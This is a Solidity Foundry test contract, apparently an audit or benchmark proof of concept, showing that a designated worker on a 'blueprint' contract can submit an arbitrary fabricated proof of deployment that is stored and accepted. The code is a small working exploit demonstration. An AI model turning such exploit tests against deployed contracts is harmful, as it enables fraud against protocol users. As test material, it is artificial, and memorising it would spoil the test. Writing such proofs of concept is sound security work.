// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_306_L00_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC4);
    address internal constant OWNER = address(0xB0B);

    function _createRequest() private returns (bytes32 pid, bytes32 reqId) {
        pid = keccak256("fabricated-proof-project");
        vm.prank(OWNER);
        reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "ZmFrZS1wcm9wb3NhbA==", ATTACKER, "https://example.com"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));
        _victim(OWNER);
        _attacker(ATTACKER);

        (bytes32 pid, bytes32 reqId) = _createRequest();

        // Attacker is the designated worker and submits an arbitrary fabricated proof.
        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(pid, reqId, "ZmFicmljYXRlZC1wcm9vZg==");

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(worker, ATTACKER, "attacker not recorded as worker");
        assertEq(
            blueprint.getDeploymentProof(reqId),
            "ZmFicmljYXRlZC1wcm9vZg==",
            "fabricated proof not stored"
        );

        // Status advanced to GeneratedProof: a second submission must revert.
        vm.prank(ATTACKER);
        vm.expectRevert("Already submitted proof");
        blueprint.submitProofOfDeployment(pid, reqId, "c2Vjb25k");
    }
}
